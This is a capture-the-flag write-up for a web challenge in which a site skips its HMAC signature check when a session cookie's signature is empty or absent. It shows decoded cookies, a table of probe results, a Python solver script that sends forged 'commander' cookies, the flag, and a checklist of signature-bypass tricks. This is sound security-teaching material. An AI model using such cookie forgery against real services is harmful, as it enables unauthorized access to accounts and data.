# Shield Wall (Web)

**Event:** UNIT7000 CTF | **Category:** Websites | **Difficulty:** Medium | **Date solved:** 29 Nov 2026

---

### In plain English
A site used a signed digital ID card to decide who was the commander. Its signature check was skipped when the signature was left empty, so an edited card with no signature was accepted.

> A **flag** is the secret code word hidden in each challenge. Finding it proves the challenge was solved.

### The detailed walkthrough
The rest of this page is the step-by-step version, with the commands I used.

---

### Challenge Description

A vault opens only for the commander. Recruits get a signed session cookie `payload.signature`, where the signature is `HMAC-SHA256(payload, secret)` and the secret is never exposed. Hint: *"Signed sessions are safe. If the signature is checked."*

```text
https://770a4dcb7d30.unit7000.site/
POST /api/login   -> sets cookie "session"
GET  /api/vault   -> commander only
Cookie: session = <base64url(payload)>.<signature>
```

---

### Reconnaissance

`app.js` showed the two endpoints (`/api/login`, `/api/vault`) and the cookie name `session`. My issued cookie:

```text
session = eyJ1c2VyIjoicmVjcnVpdCIsInJvbGUiOiJyZWNydWl0In0.k-qQznDJ_4jo8WsarZGCceMWxULB8hYomD9sF-kph9k
```

Base64url-decoding the payload (before the `.`):

```json
{"user":"recruit","role":"recruit"}
```

I can't forge a valid signature (secret hidden), so the only way in is a **verification flaw**. The tell was the hint's conditional: "**if** the signature is checked."

---

### Investigation

I forged the payload to `{"user":"commander","role":"commander"}` and probed how the server handles the signature across three variants (see `shield-wall/solve.py`):

| Cookie sent | Result |
|---|---|
| forged payload **+ reused (now-wrong) signature** | `401 {"error":"Sign in first."}` |
| forged payload **+ empty signature** (`payload.`) | `200 {"vault":"U7{...}"}` |
| forged payload **+ no signature** (`payload`) | `200 {"vault":"U7{...}"}` |

The server rejects a *wrong* signature (401) but **skips verification entirely when the signature is empty/absent** ("verify only if present"). Sending a `commander` payload with no signature opened the vault.

---

### Pivots & Dead Ends

- **Tried:** forging a valid HMAC → **Result:** impossible, secret hidden → **Why:** that's the whole point of the scheme → **Pivot to:** attacking the *verification logic* instead of signing.
- **Tried:** forged payload **+ reused signature** → **Result:** `401 Sign in first` → **Why:** verification DOES run when a signature is present, and a tampered payload breaks the MAC → **Pivot to:** the **empty/absent** signature case, which bypasses the check.
- Note: not the JWT `alg:none` bug (no alg header here), but the same family: accepting a token whose integrity was never verified.

---

### Solver Script

`shield-wall/solve.py`

```python
import requests

BASE = "https://770a4dcb7d30.unit7000.site"
# {"user":"commander","role":"commander"} base64url, no padding:
forged = "eyJ1c2VyIjoiY29tbWFuZGVyIiwicm9sZSI6ImNvbW1hbmRlciJ9"
oldsig = "k-qQznDJ_4jo8WsarZGCceMWxULB8hYomD9sF-kph9k"      # my recruit sig (now wrong for forged payload)

variants = {
    "forged + reused sig": f"{forged}.{oldsig}",  # server verifies -> 401
    "forged + empty sig":  f"{forged}.",          # server skips verify -> 200
    "forged + no dot":     f"{forged}",           # server skips verify -> 200
}
for name, val in variants.items():
    r = requests.get(f"{BASE}/api/vault", cookies={"session": val})
    print(f"[{r.status_code}] {name:22} -> {r.text[:200]}")
```

---

### Flag

`U7{unsigned_means_untrusted_4adfb8645b}`

---

### Tools Used

- `app.js` source: endpoints + cookie name
- Python (base64): decode payload, forge `commander` payload
- Python `requests`: replay `/api/vault` with each signature variant

---

### Key Takeaways

- When you can't forge a signature, attack the *verification logic*: try empty sig, missing sig, `alg:none`, and a wrong-but-present sig to map how the server branches.
- A 401 on a wrong signature doesn't mean the scheme is safe: test the **absent** signature separately; "verify only if present" is a common flaw.
- Decode the base64url payload first to learn the exact field to tamper (`role`).
